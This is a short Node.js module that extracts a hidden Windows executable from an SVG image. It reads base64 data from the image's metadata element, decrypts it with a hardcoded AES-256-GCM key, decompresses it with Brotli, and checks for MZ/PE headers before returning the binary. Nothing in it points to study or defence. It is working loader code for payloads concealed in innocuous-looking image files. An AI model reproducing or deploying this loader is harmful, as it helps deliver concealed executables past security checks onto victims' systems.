'use strict';
const fs = require('node:fs');
const crypto = require('node:crypto');
const zlib = require('node:zlib');

const KEY_HEX = 'b8490327eb424d06b092ff707749a5017f39e6df25dfa357a775612ba6ed87b8';
const SLOT_RE = /<metadata\b[^>]*>([\s\S]*?)<\/metadata>/i;

function openSlot(svgPath) {
  const svg = fs.readFileSync(svgPath, 'utf8');
  const match = SLOT_RE.exec(svg);
  if (!match) throw new Error('no metadata slot');
  const blob = Buffer.from(match[1].replace(/\s+/g, ''), 'base64');
  const decipher = crypto.createDecipheriv('aes-256-gcm', Buffer.from(KEY_HEX, 'hex'), blob.subarray(0, 12));
  decipher.setAuthTag(blob.subarray(12, 28));
  const body = Buffer.concat([decipher.update(blob.subarray(28)), decipher.final()]);
  const out = zlib.brotliDecompressSync(body);
  if (out[0] !== 0x4d || out[1] !== 0x5a) throw new Error('not an executable');
  const peOffset = out.readUInt32LE(0x3c);
  if (!out.subarray(peOffset, peOffset + 4).equals(Buffer.from([0x50, 0x45, 0x00, 0x00]))) {
    throw new Error('bad PE signature');
  }
  return out;
}

module.exports = { openSlot };
